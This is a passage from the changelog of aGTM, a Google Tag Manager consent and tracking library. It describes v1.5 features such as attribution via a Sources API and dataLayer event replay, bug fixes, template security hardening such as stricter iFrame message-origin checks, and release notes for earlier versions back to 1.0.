4. **Empty-config promoting anything.** `hasRequiredConsent('','','')` returns `true` when no `consent_service`/`_purpose`/`_vendor` is configured (default-permissive for tenants without a consent gate). Combined with finding #2, an empty/corrupt POST payload would be considered "granted" and trigger promote. Fix: gate both the forward and lazy paths on an explicit signal — at least one of `services`/`purposes`/`vendors` must be non-empty before promote can fire.

5. **Library-side race condition.** Two concurrent consent POSTs (e.g. CMP fires `update` twice in quick succession): POST #1's promote succeeds, library adopts `C.*`. POST #2's promote 404s (session already migrated) → server falls back to echoing `finalUid=cpUid` (still F.* from the cookie at request time) → library was overwriting the C.* with the F.* fallback. Fix: library only adopts `resp.uid` when it starts with literal `C.` — never downgrades an already-promoted C.* to a fallback F.*. Also short-circuit the response-body parse on empty body to remove log noise on legacy server responses.

Three new tests cover the hardening (F.* race-safety, non-C-prefix defensive, `generateCookieUid` format contract). Smoketest gap: steps 19/20 hand-construct test users with `.` separators instead of round-tripping through `generateCookieUid()` — that's why finding #1 wasn't caught pre-launch. Worth a follow-up smoketest amendment.

### Sources API integration (sGTM Client → api4sources)

- New: optional POST to a Sources API on every aGTM.js request. The sGTM Client builds the payload (`user_id`, `page_location`, `referrer`, `timestamp`) from the integration code's `?c=` base64 (page URL + referrer) and the resolved session uid. Tenant is reused from `tenant_id`.
- Race-free: the POST fires after the Session API step completes, so api4sources' `customer_sessions:{tenant}:{user_id}` Redis lookup hits the just-written session.
- **Response capture (sequential):** the POST is now awaited (changed from fire-and-forget) so its response payload can be captured. On 2xx, **every non-meta top-level field** is copied into `sessionData` (meta = `ok`/`tenant`/`session_id`/`ts`/`skipped`/`reason`; reserved session keys `uid`/`sid`/`consent`/… blacklisted so the API can't clobber the session; empty/null values skipped). The flat affiliate `source` (last-cookie-win, e.g. `it_webgains`) lands at `aGTM.d.session.source`, readable in webGTM via a plain GTM "JavaScript Variable", no custom template. A **non-empty** `source`/`attribution` is enough to carry the session through even a degraded Session API response (no `sid`/`consent`) — an empty `source` is skipped at capture. On timeout/error/non-2xx nothing is captured and delivery proceeds. Adds one internal round-trip to /aGTM.js latency (an api4sources outage can delay `/aGTM.js` up to the 1500 ms timeout — monitor it).
- **Inline attribution (opt-in):** with `sources_attribution` on, the POST appends `?attribution=true&method=<sources_method>` and the returned `attribution` object is wrapped by method into `sessionData.attribution`, feeding the library's `resolveAttribution()` HYBRID merge (see library-side section) — **one request** for source + attribution instead of a separate GET.
- **URL build:** `sources_api_url` holds the bare base **without** tenant/query; the Client appends `/{tenant}` (and the attribution query after it). Help text warns against baking tenant/`?attribution=true` into the field (produces `…/tp/sources/acme/?attribution=true/acme`).
- New template options (sGTM Client): `sources_enabled` (boolean, default false), `sources_api_url` (text), `sources_attribution` (boolean, default false), `sources_method` (SELECT, default `last_touch`). Tenant is reused from the existing `tenant_id` field.
- The aGTM library's only involvement is the preset-gate widening + deep-copy that carry `cfg.session.source`/`cfg.session.attribution` through to `aGTM.d.session.*`; the POST itself is purely server-side.
- **Hardening (F-01/F-02):** `sources_method` is now validated against the five api4sources methods (`last_touch`/`first_touch`/`last_click`/`first_click`/`last_non_direct_click`) at config time — a stale or overridden value falls back to `last_touch` instead of requesting/wrapping attribution under an invalid key. An empty `attribution {}` in the Sources response is no longer wrapped, so it can't create a dead `aGTM.d.attribution[method]` entry. Applied byte-identically to `sgtmClient/template.tpl` and `sgtmClient/src/…`.
- Test client: `internal/api/smoketest.tpl` (gitignored) extended with sources steps 5-8 (insert, dedup, referrer-change insert, no-active-session skip). Sources steps reuse the session created in step 1 (same Redis), so the original 4 session steps are the precondition; sources steps run only in auto-mode (`?auto=1` / `?format=json`), not in the manual single-step wizard.
- Smoketest: step 6 (sources-dedup) gained a configurable retry loop (`step6_max_attempts`, default 3) with no-op session GETs between attempts to mask api4sources eventual-consistency lag.
- Smoketest: step 3 (consent re-read) gained a `step3_warn_only` toggle (default on). Missing consent on the immediate re-read now produces a yellow `WARN` instead of a red `FAIL`, and the overall verdict can now be `PASS_WITH_WARN`. Rationale: production consent flow doesn't depend on this read — the CMP delivers consent later asynchronously. Hard Phase-0 semantics still available by unchecking the toggle.

### Attribution read-back (HYBRID merge, library side)

- New `aGTM.f.resolveAttribution(method)`: returns the 11-field attribution object (`sou`, `cam`, `med`, `camid`, `cli`, `clp`, `cls`, `afs`, `sre`, `lcs`, `fss`) for the given method by merging the current page's URL/referrer with `aGTM.d.session.attribution[method]` from the sGTM Client. The current URL wins for browser-derivable fields (utms, click-IDs, referrer); the API fills in cross-session-memory fields (`afs`, `lcs`, `fss`) and serves as fallback when the URL is empty (the current URL is always the freshest source, so it takes precedence for anything the browser can derive).
- New `aGTM.f.parseUrlParams(qs)`: minimal ES5 query-string parser used by `resolveAttribution`. Handles percent-encoding, `+`-as-space, and survives malformed URI sequences without throwing (fail-soft per-decode: bad keys/values fall through to their raw form rather than crashing the parse for the rest of the URL).
- Click-ID detection iterates a deterministic ordered list (`gclid, fbclid, msclkid, ttclid, gbraid, wbraid`) so two click-IDs in one URL produce a stable result (`gclid` wins on collision) regardless of JS engine.
- `aGTM.f.config()` now populates `aGTM.d.attribution[method]` for every method present in `cfg.session.attribution` (the sGTM Client always normalises to a keyed-by-method shape, even for single-method requests). GTM tags read e.g. `aGTM.d.attribution.last_touch.sou`. No-op when the preset is absent — standalone integrations are unaffected.
- Session-acceptance gate widened from `cfg.session.sid || cfg.session.consent` to also accept `cfg.session.attribution` and `cfg.session.source`, so attribution-only or source-only payloads are not silently dropped (the latter survives even a degraded Session API response with no `sid`/`consent`).
- New default `aGTM.d.attribution = {}` in `objinit`, so consumers can rely on the object always existing.

### Attribution read-back (sGTM Client wiring) — reworked into the Sources POST

- The standalone Attribution API **GET** (`fireAttribution` + template options `attribution_enabled`/`attribution_methods`/`attribution_api_url`) was added during v1.5 development but **removed before release**: it was end-to-end non-functional — it built `…/tp/sources/…?methods=` instead of hitting the `…/tp/attribution/…` endpoint, so it always 404'd. Since v1.5 is unreleased, no migration path is required.
- **Replaced by inline attribution on the Sources POST:** `POST /tp/sources/{tenant}?attribution=true&method=<…>` returns the `attribution` object in the same response (api4sources contract). The Client wraps it by method into `cfg.session.attribution`, which feeds the unchanged library-side HYBRID merge above. One round-trip instead of two; no wrong-endpoint trap. Gated by the `sources_attribution` checkbox; method chosen via the `sources_method` SELECT.
- Session-passthrough gate in `buildAndSend` widened to also accept `sessionData.attribution` and `sessionData.source`, so attribution-only or source-only payloads (no `sid`/`consent` to forward) are not silently dropped.

### sGTM Client: Pre-aGTM Init Script + CMP Loader Pattern

- New template option group **Pre-aGTM Init Script** (`pre_init_enabled`, `pre_init_code`): a multi-line JavaScript field whose content is prepended verbatim to the `/aGTM.js` response, before the aGTM library is parsed. Wrapped in an IIFE inside `try/catch` — runtime errors are logged to the browser console as `[aGTM preInit]` and do not break aGTM. Syntax errors still abort parsing of the whole response, so the help text recommends syntax-checking before publishing.
- New documentation section **CMP Loader Pattern** (in `sgtmClient/README.md`): a separate Web GTM container with `noConsent: true` is the recommended way to load a CMP before aGTM checks consent (no shared blast radius, standard GTM workflow). The Pre-aGTM Init Script field is positioned as a fallback for cases where a separate container is not viable.

### GTM template "DL Repeat" — replay engine moved into the library (v1.5)

- **New library function `aGTM.f.dlrepeat(cfg)`.** The whole DL-Repeat / late-enrichment engine now lives in `aGTM.js`. The GTM tag was reduced to a thin wrapper that collects its settings and calls `aGTM.f.dlrepeat()` once. The library watches the chosen source (`aGTM.d.f` / `aGTM.d.dl` / live `dataLayer`) for the configured wait-event(s) and, once all are present (or after the timeout), repeats the matching earlier events itself (marked `aGTMrepeated = true`).
- **Single trigger.** Because the library can poll the dataLayer (the GTM sandbox cannot), the tag now needs only **one** trigger (e.g. All Pages). The previous multi-event trigger (`aPageview|user_data|aGTM_repeat_fallback`) and the `aGTM_repeat_fallback` re-trigger control event are gone. `fallbackTimeout` is now an internal wait, not a re-trigger.
- **Requires the aGTM library v1.5+.** The tag checks for `aGTM.f.dlrepeat` and logs a warning + does nothing if the library is older. Tag template permissions reduced to `aGTM.f.dlrepeat` (execute) + `aGTM.f.rReplace` (execute).
- Idempotency unchanged in effect: at most one replay per page (`aGTM.d.dlrepeatDone`) + the `aGTMrepeated` loop-skip → no double `purchase`, no loop. Tag field help texts rewritten in plain language. Tag template version → 1.5.
- **Opt-in error signal `aGTM_repeat_fallback`** (checkbox "Fire an error event if the wait-event(s) never arrive"): pushed **only** on the timeout-fallback path (wait-event never came → unenriched replay) **and only when at least one event was actually repeated** (`aGTMrepeatCount >= 1`), with `aGTMrepeatCount` + `aGTMrepeatSource`. Trigger a monitoring/alert tag on it. Nothing is emitted on a normal enriched replay, nor when there was nothing to replay. The event also carries **`aGTMrepeatMissing`** (comma-list of the gate event(s) still absent at the timeout — the culprit, e.g. `user_data`; a conditional gate whose discriminator never arrived reports that discriminator) and **`aGTMrepeatWaited`** (the give-up threshold in ms), so a monitor can see exactly *what* never arrived instead of just *that* a fallback happened.
- **Conditional wait-events (`gateEvents` `?if=` syntax).** A wait-event can now be made conditional so it is only required for the visitors who actually receive it: `G?if=E[A]` requires `G` only when an event `E` with a non-empty attribute `A` exists, `G?if=E[A:V]` only when `E.A === V`, `G?if=E` only when an event `E` exists at all (empty = `null`/`undefined`/`""`; a token without `?if=` is always required, unchanged). The predicate reuses the `event[attr]`/`event[attr:value]` **parse** syntax of `consent_events` (note: the gate's bare `[A]` means non-empty, whereas `consent_events`' `[attr]` matches on mere presence; `[A:V]` is a strict string compare). A malformed predicate fails safe to unconditional (never silently drops the gate), and an as-yet-absent discriminator event makes the gate wait rather than replay unenriched. **Motivating production case (a live shop):** gating site-wide on `user_data` (which only logged-in users receive) made *every guest on every page* run into the 1.5 s timeout and fire `aGTM_repeat_fallback` — ~7.6M "Repeater Error" exceptions / 28 days. With `aPageview, user_data?if=user[id]` guests replay in order immediately (no wait, no fallback), while logged-in visitors still wait for enrichment and the control event fires only on a genuine miss. Fully backward-compatible; only `aGTM.f.dlrepeat`'s gate evaluation changed.

### GTM template "DL Repeat" — live dataLayer replay source (v1.4)

- **New "Live GTM dataLayer" replay source.** `aGTM.d.dl` only ever contains events dispatched through `aGTM.f.fire` — raw `dataLayer.push({...})` events (all most shop plugins, e.g. Shopware, can emit) never enter it. The new source replays the real `dataLayer` (`window[gdl]`, name read from `aGTM.c.gdl`, default `dataLayer`), so late-enrichment works for shops that push commerce/enrichment events straight to the dataLayer. Same gate / fallback / per-page-watermark / loop-protection logic; separate watermark key `aGTM.d.repeatMaxLive`. New permissions: read `dataLayer` + `aGTM.c.gdl`, read/write `aGTM.d.repeatMaxLive`. Use the whitelist to scope the replay (the live dataLayer also holds `gtm.*` internals).

### GTM template "DL Repeat" — late-enrichment replay (v1.3)

Feature requested by the GTM team (2026-06-24), built on top
of the v1.2 bug fixes:

- **New "Replay source" option.** In addition to the pre-load buffer (`aGTM.d.f`, default, unchanged), the tag can now replay the **post-load event log** `aGTM.d.dl` — events fired *after* GTM/consent loaded. Use case: an enrichment event (e.g. `user_data` with hashed identifiers) arrives after `view_cart`/`purchase`; triggering this tag on the late event repeats the earlier events (marked `aGTMrepeated = true`) so Enhanced Conversions / Criteo etc. fire again with full data. Storage-free (RAM only).
- **Gate event(s)** (AND-joined): the replay runs only once the configured event(s) are present in the log. Required when the tag triggers on more than the enrichment event (e.g. an early anchor for the fallback); blank only when triggering solely on the enrichment event. Use the whitelist to scope the replay to the commerce events that need enrichment. Only one `source=dl` replay tag per page (consumer tags fire on `aGTMrepeated=true`).
- **Fallback timeout** (default 1500 ms): if the gate event never arrives (e.g. guests without `user_data`), the replay runs once anyway (unenriched) so no consumer tags fail. Implemented via `aGTM.f.timer` firing an `aGTM_repeat_fallback` re-trigger event; the tag trigger must include that event and an early anchor (e.g. `aPageview`).
- **Dedup / no double conversion:** each source event is repeated at most once per page (per-page watermark + in-code skip of `aGTMrepeated === true`), even on multiple trigger fires — critical for `purchase`. Replays preserve original order; optional "clear ecommerce between events" avoids object bleed.
- Also aligns the send-type checks with their checkbox labels — the `aGTMdl`-based check was inverted (`aGTMdl === true` marks raw GTM dataLayer items; `aGTM.f.fire` events carry no `aGTMdl`), which is also why `agtmFired` is the correct default for the primary "replay aGTM.f.fire events" use case.
- Requires new template permissions: read `aGTM.d.dl`, read/write `aGTM.d.repeatMax` and `aGTM.d.repeatFallbackScheduled`, execute `aGTM.f.timer`.

### GTM template "DL Repeat" — bug fixes (v1.2)

Bug review reported by the GTM team (2026-06-24). All five
confirmed against the source and fixed in `gtm/tags/dl-repeat/aGTM tag - DL Repeat.tpl`:

- **maxEvents counted checked instead of repeated events** — `count++` ran at the top of the loop before all skip filters, so internal `gtm.*`, blacklisted, non-whitelisted and message events consumed the budget; in the worst case 0 events were repeated. Now counted only right before the event is actually fired.
- **Whitelist/blacklist wildcards** — native `String.replace('*','.*')` only replaced the first `*` (patterns like `*view*` broke) and comma-separated entries were never trimmed (`a, b` produced `^ b$` and never matched). Now uses `aGTM.f.rReplace` (global) and trims each entry.
- **No idempotency / loop protection** — the whole buffer was re-fired on every tag execution. Added an in-code skip of events already carrying `aGTMrepeated === true` (loop protection) and an `aGTM.d.repeatDone` once-per-page guard so a trigger firing more than once per page no longer duplicates events.
- **maxEvents default 100** — the default was only applied when GTM passed it as a string; a numeric default slipped through to "unlimited". Now accepted as both string and number (and the field default is a string).
- **Ineffective permission guard** — a missing `access_globals` permission only logged a warning and then fired anyway. Now aborts.
- **Config trap** — with both send-type checkboxes off the tag silently did nothing. "Send Events fired via aGTM.f.fire" now defaults to on, with help text noting at least one must be enabled.

### GTM template "Pageview Events" — idempotency + cleanup (v1.5 release-gate)

Template audit finding on `gtm/tags/pageview-events/aGTM tag - Pageview Events.tpl`
(+ library side `aGTM.js`, tag `1.0 → 1.1`):

- **URL-listener resource leak (library)** — `aGTM.f.urlListener` re-wrapped `history.pushState`/`replaceState` in a fresh Proxy on every call, registered another polling interval (timer names carry a unique suffix, so there is no dedup and the extra `setInterval` is never stopped) and added another popstate/hashchange listener. Called from both `gtm_load` and the Pageview tag (or a multi-trigger SPA setup), these accumulated unbounded. (Duplicate events were already suppressed by the shared `last_url` dedup; the defect was the leak, not double firing.) It is now guarded by `aGTM.d.urlListener_active` and runs its setup only once — the first caller wins, a later call with different parameters is intentionally ignored. New test `test/urllistener_idempotent.test.js`.
- **Debug logs in production** — removed the two unconditional `logToConsole` calls around the URL-listener activation (the `logging` permission was scoped to all environments).
- **README default corrected** — the documented default event name was `vPageview`; the tag actually defaults to `aPageview` (the `vPageview` name was deprecated in v1.4). Example, template filename, version and a broken overview link fixed too.
- **Least-privilege / dead code** — dropped the dead `require`s (`logToConsole`, `setInWindow`, `copyFromWindow`, `queryPermission`), the now-unused `logging` permission, and the commented-out WebGL bot-detection block.
- Deferred: GTM `___TESTS___` scenarios (systemic F-41); finer `access_globals` granularity (systemic F-42).

### GTM template "Form Events" — config traps fixed (v1.5 release-gate)

Template audit finding on `gtm/tags/form-events/aGTM tag - Form Events.tpl`
(tag `1.0 → 1.1`). Rendered several fields ineffective:

- **Form-click event name field was dead** — the code read a non-existent `startevent` field instead of `clickevent`, so the event name was always hard-coded to `form_start`. It now reads `clickevent` and defaults to `form_click` (the field default). **Behaviour change / upgrade note**: integrations that relied on the accidental `form_start` name now emit the value configured in the field (default `form_click`) — repoint any GTM trigger listening for `form_start` to your configured click event name, otherwise it silently stops firing.
- Cleanup: removed the dead `logToConsole` require and the unused `logging` permission (consistency with the Pageview tag).
- **`maxclicks` was always 1** — the guard only accepted a string, but the NUMBER field passes a number, so any configured limit was ignored. It now accepts number and numeric string with a NaN / `<= 0` guard.
- **Click counter was global** — a single `aGTMformClicks` number capped the click event across all forms on the page combined. It is now a per-form map, so `maxclicks` applies to each form independently.
- **Null-deref fix** — a focused field without a resolvable `<form>` ancestor (`el.form === null`) no longer throws on `el.form.id`.
- Docs: README version/link/license (MIT → Apache-2.0) corrected.
- Tests: GTM `___TESTS___` scenarios remain part of the systemic test buildout.

### GTM template "iFrame Support" — security hardening (v1.5 release-gate)

Template audit finding on `gtm/tags/iframe-support/aGTM tag - iFrame Support.tpl`
(+ library side `aGTM.js`). The tag processed foreign-origin `postMessage`s
fail-open; fixed to fail-closed (tag `1.0 → 1.1`):

- **Opaque-origin bypass** — an opaque / non-http origin (sandboxed or `srcdoc` frames reporting origin `"null"`, `data:`/`blob:`) resolved to an empty hostname, which skipped the allow-list check entirely and let the message through even when an allow-list was configured. Opaque origins are now **always rejected**; a configured allow-list is enforced strictly.
- **dataLayer injection via event-less messages** — foreign messages without a valid `event` were unconditionally merged into the predefined event and fired. Now only messages carrying a non-empty `event` are processed.
- **Handshake origin hijack (library)** — `aGTM.f.ifHSlisten` adopted the sender origin of any message matching the handshake string, so a sibling frame or injected script could forge the handshake and redirect all outgoing iFrame events. It now accepts the handshake only from `window.top` (`e.source === window.top`). The top-side `targetOrigin: "*"` broadcast is retained (fixed non-sensitive token) and documented as safe because security is enforced on the receiver.
- **Cross-message state leak** — the predefined event object `o.d.e` was mutated in place on every message (and pushed to the queue by reference), so parameters leaked between messages. It is now an immutable base cloned per message.
- **Dead code** — removed the unreachable `o.c.eventname` branch.
- **Docs / defaults** — hostname-filter help text and README now warn that an empty list accepts any http/https origin (trusted same-site only) and that opaque origins are always rejected.
- **Tests** — library regression test `test/iframe_handshake.test.js` (handshake accepted from top, forged handshake rejected, wrong payload / non-iframe ignored, queue flushed to the verified origin). GTM `___TESTS___` scenarios remain part of the systemic test buildout.

### GTM template "Timer Events" — validation + least-privilege (v1.5 release-gate)

Template audit finding on `gtm/tags/timer-events/aGTM tag - Timer Events.tpl`
(tag `1.0 → 1.1`):

- **Ineffective NaN guard → 0ms timer** — `makeNumber('abc')` returns `NaN` and `typeof NaN === 'number'`, so the old `typeof` guard let non-numeric seconds through and `makeInteger(NaN*1000)` armed a 0ms timer; combined with `repeat = 0` (unlimited) that is a tight loop hammering `aGTM.f.fire`. Seconds are now validated via the NaN self-inequality and any non-positive or sub-millisecond value (rounds to 0ms) is skipped. **Both ends closed:** very large seconds are clamped to the 32-bit `setInterval`/`setTimeout` ceiling (`2147483647` ms, ~24.8 days) so they cannot overflow the browser timer and fire immediately. `repeat` falls back to a single fire for non-numeric/negative input; `0` stays "unlimited".
- **Duplicate loop removed** — the additional-parameter table was merged into the event twice; now once.
- **Least-privilege** — only `execute` on `aGTM.f.timer` remains; the dead `logToConsole` require, the `logging` permission and the read/write `aGTM` + `aGTM.f.fire` globals were removed.
- **Known limitation documented** — `aGTM.f.timer` creates an independent, never-stopped timer per tag run; unlimited `repeat` on a multi-firing trigger accumulates. Prefer a finite repeat or a once-per-page trigger.
- Tests: `___TESTS___` scenarios cover the seconds/repeat validation (GTM-only; systemic bun coverage remains F-41).

### GTM template "Copy Events" — dead observer removed + least-privilege (v1.5 release-gate)

Template audit finding on `gtm/tags/copy-events/aGTM tag - Copy Events.tpl`
(tag `1.0 → 1.1`):

- **Dead `document.body` MutationObserver removed** — a stray `aGTM.f.observer` call installed a permanent subtree observer that never matched a copy event but ran on every DOM mutation (needless SPA load). The real listener is `aGTM.f.addElLst`.
- **Least-privilege** — removed the `logging` permission, the dead `logToConsole`/`copyFromWindow` requires, the read/write `aGTM` global and the now-unused `aGTM.f.observer` grant; `aGTM.f.rTest` is execute-only.
- Corrected copied/misleading comments; README license (MIT → Apache-2.0), link and version fixed.
- Tests: `___TESTS___` scenarios cover type detection (string/email/phone), the contact prefix, text filtering, parameter merge and the non-string guard.

### GTM variable templates — guards + docs (v1.5 release-gate)

Template audit findings on the three variable templates:

- **Consent Check** (`aGTM var - Consent Check.tpl`, `1.1`) — **empty-value config trap fixed**: `indexOf('')` returns `0`, so an empty "String value to check" granted consent for every non-empty field. An empty value now returns not-granted. Least-privilege (dead `logToConsole` require, `logging` permission and unused read `aGTM` global removed). README documents the `stringify` field + empty-value behaviour.
- **Consent Info** (`aGTM var - Consent Info.tpl`, `1.1`) — internal `displayName` corrected ("aGTM var - Consent" → "… Consent Info"). Documented (README + inline note) that the `cm`/`all` modes read `aGTM.d.cm`, which is written by the **Consent Mode tag**, not the library — without that tag, or when evaluated before it runs, the signals fall back to all-denied (tag coupling + ordering race). Documented the `base64` field. Least-privilege cleanup.
- **Content Counter** (`aGTM var - Content Counter.tpl`, `1.1`) — **null guard**: `aGTM.f.pageinfo` returns `undefined` before aGTM has loaded; `o.words`/`o.images` then threw. It now falls back to an empty object and returns `0`. Least-privilege cleanup. README license/link/version fixed.
- Tests: `___TESTS___` scenarios added to all three (GTM-only; systemic bun coverage remains F-41).

### GTM templates — systemic license + least-privilege sweep (v1.5 release-gate)

- **License** — every remaining tag/variable README stated the **MIT** License; the project is **Apache-2.0**. All corrected. Dead dash-style `.tpl` references (both clickable links and inline prose) fixed to the real space-containing filenames across all templates.
- **Least-privilege (F-42)** — the over-broad read/write `aGTM` `access_globals` key was statically confirmed dead (no `copyFromWindow`/`setInWindow` on it; every `callInWindow` target has its own execute grant) and removed from the core `aGTM Tag`, Form, Pageview and iFrame templates; iFrame additionally dropped its dead `logToConsole`/`copyFromWindow` requires and the `logging` permission. The Pageview `aGTM.f.rmLstn` grant (previously missing for the latent listener-removal path) was added so code and permissions are honest.

### sGTM Client — server-template tests + source-sync tooling (v1.5 release-gate)

- **Tests (#18)** — the sGTM Client server template (`sgtmClient/template.tpl`) had a single assertion-less smoke test; it now carries **8 real `___TESTS___` scenarios** covering the synchronously reachable request logic: the consent-store POST handler (uid echo, cookie-fallback uid, encrypted-payload 501 guard, cookie write in cookie-consent mode, disabled-store no-op) plus GET routing (bot-403 on missing client IP, unknown container id, non-matching route). Verified in the GTM server-container Tests tab. The `/aGTM.js` config-building path (`buildAndSend`) is deliberately not unit-tested here: it is reachable only after the async Session-API `sendHttpGet().then()`, whose microtask runs after the synchronous test assertions (and leaks across scenarios in the GTM test harness) — so it stays covered end-to-end by the internal API smoketest (finding F-44).
- **Source-sync tooling (F-43)** — `scripts/update-sgtm-template.js` now injects the freshly built `aGTM.base64` blob into **both** the template's sandboxed block **and** `sgtmClient/src/aGTM-sGTM-Client-jsSourceCode.js`, so the human-readable client source no longer drifts from what ships (it had gone stale, 38 432 vs 47 588 chars). Idempotent; keeps the byte-identity invariant automatic across library rebuilds.

### GTM template "DL Repeat" — version-guard warning visible in production (F-28)

- The `logging` permission `environments` was widened from `"debug"` to `"all"` so the unconditional "aGTM.f.dlrepeat not found — update the aGTM library to v1.5+" guard actually surfaces in live containers (where a stale library manifests). The other two log calls stay `cfg.debug`-gated, so no live noise. Tag 1.5 → 1.5.1.

### Other v1.5 fixes and additions

- Bug fix: `consent_events` config option now wired up via `config()` (was never read from user config)
- Bug fix: `consent_events` indexOf check wrapped with commas — first event name in list was never matched
- Bug fix: `consent_event_attr` bracket-notation parser implemented in `config()` (`'event[attr:val]'` syntax now works); `consent_event_attr` initialised to `{}` to prevent TypeError
- Bug fix: `dlOrgPush: 'restore'` now works — code checked for `'replace'` but docs said `'restore'`
- Bug fix: `aGTM.f.proxySupport` called without `()` in `urlListener` — was always truthy, browser support check never ran
- Bug fix: `new URL()` (ES6) replaced with ES5-compatible equivalents in `gtm_load()`
- Bug fix: `stoptimer()` used wrong clear function — `rp===1` (setTimeout) now gets `clearTimeout`, all others get `clearInterval`
- Bug fix: `dlOrgPush` hook detection fired a false positive when gtag.js or a second GTM container re-wraps `dataLayer.push` — fixed by checking `/sandbox/i` on the new function and silently updating the baseline instead of firing an exception
- Performance: `dlOrgPush` check now uses reference equality (`!==`) as first guard instead of `toString()` comparison — `toString()` only called when the reference actually changed; result cached in `pushStr` and reused for both the sandbox check and the `fct_hook` field
- New event property `_noDLPush`: when `true` in a `fire()` call, the event is tracked internally (`aGTM.d.dl`, `aGTM.l`) and POST transport fires, but `sendnaus()` / `iFrameFire()` are skipped — the event is not pushed to the GTM dataLayer; `sendnaus_callback` is still called; combine with `_noConsent` and `_post` for Google-independent event transport
- New event properties documented: `_post`, `_noConsent` (already present, now in README event-properties table)
- iframe queue bug fixed: `iFrameFire()` now correctly queues to `aGTM.d.f`
- Consent polling interval changed from 1000ms to 500ms
- POST transport layer added: `aGTM.f.xsend()` for direct HTTP POST, `aGTM.f.enc()` for payload obfuscation
- New config options: `transport_url`, `transport_enc`, `transport_salt`
- `aGTM.f.xsend()` returns the `XMLHttpRequest` instance so callers can attach `onreadystatechange`
- aEvents sGTM Client Template: bug fix — `parsePlain()` now accepts already-parsed objects from POST body; null guard before `eventObj.consent` access; OPTIONS preflight handler added; POST body reading alongside GET query parameter support
- aEvents GTM Tag Template: new `bypassConsent` option routes via `aGTM.f.fire()` with `_noConsent: true + _noDLPush: true`; new `includeSession` option enriches events with `aGTM.d.session` fields; salt fallback reads `aGTM.c.transport_salt`/`session_salt` when no local salt configured
- Code: unused `var dl` removed from `sendnaus()`
- Docs: German inline comments in `ifHandshake()` translated to English
- Docs: `README.md` build instructions updated from npm to Bun
- Docs: `README-for-Developers.md` release flow now references `CHANGELOG.md` (not `README.md`)
- Docs: `README.de.md` added — German quickstart for GTM developers
- Docs: removed the legacy `ck` URL-parameter section (`ckServices`/`ckVendors`/`ckPurposes`, `ck=0|1|2`) from `README.md` — it documented a feature superseded by the v1.5 POST transport + consent-store (`/aGTMconsent`). *(Corrected 2026-09-29: the 1.4.x library DID append `&ck=1|2` to the gtm.js URL; the v1.5 library dropped it in `271ac23`, so the section was dead only for 1.5.)* See `docs/open-decisions.md` OE-2.
- CMP `consent_check` short-circuit (`if (action == 'init' && hasResponse) return true;`) is now load-bearing for the preset-with-consent fast path; new test `cmp_short_circuit.test.js` enforces the pattern across all `cmp/cc_*.js` files
- Foundation for standalone aGTM usage without webGTM
- New CMPs: JTL Consent, JTL EU Cookie
- New GTM Variable Templates: Consent Check, Consent Info
- GTM template files renamed (spaces instead of dashes)
- Brand icon (thumbnail) downsized to 64×64 PNG8 across all GTM templates (~10.4 KB → ~2.6 KB each), shrinking every template's stored size
- Build system migrated to Bun (`bunx terser`); no `npm install` required
- `VERSION` file as single source of truth for version number; build propagates to all files
- `sgtmClient/template.tpl` base64 payload and version auto-updated on each build
- Test suite grown from 75 to 1625 tests across 88 files (`bun test` in a clean checkout of the release tag; two template guards also scan untracked `.tpl` files, so a working tree can count more)
- Debug `console.log` removed from `urlListener`
- String obfuscation for Google identifiers unified

## Version 1.4.4 — *27.10.2026*
Maintenance line `release/1.4.x`; embedded in sGTM Client 1.4.7, no separate library tag.
- **The opt-out holds:** `?aGTMoptout=1` stores the objection for 13 months, renewed on every
  visit, value = day of the objection, written for the registrable domain; `?aGTMoptout=0`
  deletes it. Before: a host-only session cookie. `aGTM.d` is no longer undefined after an opt-out

## Version 1.4.3 — *20.10.2026*
Maintenance line `release/1.4.x`; embedded in sGTM Client 1.4.4, no separate library tag.
- **The consent gate is fail-closed:** `aGTM.f.chelp()` no longer counts a configured
  condition against an empty grant as satisfied (CCM19, Cookiebot and Usercentrics report
  "deny all" that way and loaded GTM after it)
- **Breaking:** with `gtmPurposes`, `gtmServices` and `gtmVendors` all empty, GTM is not loaded;
  new option `allowEmptyConsentConditions` (default `false`) to run without a gate on purpose.
  `cmp: 'none'` and the iframe mode are unaffected

## Version 1.4.2 — *11.09.2025*
- CMP cookie-storage check added for Service/Vendor/Purpose
- Bot Check API added to sGTM template
- GTM Variable Templates added
- New CMPs: Shopware 5 Cookie, Shopware 6 Cookie
- Bugfix in OneTrust CookiePro Consent Check

## Version 1.4.1 — *04.07.2025*
- Improved Usercentrics v3 Consent Check
- New CMP: Shopify Consent
- Improved Click Listener
- aGTM Configurator added (thanks to Marco Brenn, InBiz)

## Version 1.4 — *27.05.2025*
- `sStrf` function improved
- Click Listener Tag: outbound click bug fixed, configurable event name added
- Pageview Template: virtual pageview support added; event renamed from `vPageview` to `aPageview` (**breaking**), `vPageview` deprecated (removed in 2.0)
- dataLayer monitoring and restoring feature added (`dlOrgPush`)
- `aGTM.f.init()` removed from end of `aGTM.js` and `aGTM.min.js`
- New Base64 version `aGTM.base64` added

## Version 1.3 — *25.03.2025*
- sGTM Client Template added
- Custom `JSON.stringify` function to handle circular objects
- Fix for non-object dataLayer entries
- New CMPs: Secure Privacy, Perspective Funnel

## Version 1.2.2 — *10.02.2025*
- Exception handling for unexpected event objects
- Bugfix for initialization with legacy CMP functions
- MS Consent Mode bug fixed

## Version 1.2.1 — *22.01.2025*
- New and updated CMP functions
- Fix for missing `aGTM.n` object

## Version 1.2 — *07.11.2024*
- New GTM option `noConsent`: fire container without consent check
- New CMP option `none`: skip consent check entirely
- New setting `sendConsentEvent`
- aGTM can now load without injecting a container
- OptOut function added
- Bugfix for multiple GTM containers
- MS Consent Mode added to Consent Mode Template
- New CMP functions
- GTM templates moved into per-template subdirectories

## Version 1.1.3 — *27.06.2024*
- GTM PING filter in `fire` function
- New settings in GTM Repeat and Click Templates

## Version 1.1.2 — *19.06.2024*
- Bugfix for JS Error Listener
- New CMPs: Shopware Acris Cookie, Clickskeks

## Version 1.1.1 — *13.06.2024*
- Bugfix for DOMready/PAGEready listener and vPageview template

## Version 1.1 — *04.06.2024*
- Improved functions for GTM Custom Template usage
- New GTM Template: Pageview/State Events with device info and bot detection
- **Breaking:** default values of `dlStateEvents` and `vPageview` changed from `true` to `false`

## Version 1.0.1 — *28.05.2024*
- Bugfix in `config` function
- Documentation adjustments

## Version 1.0 — *10.04.2024*
- Initial release
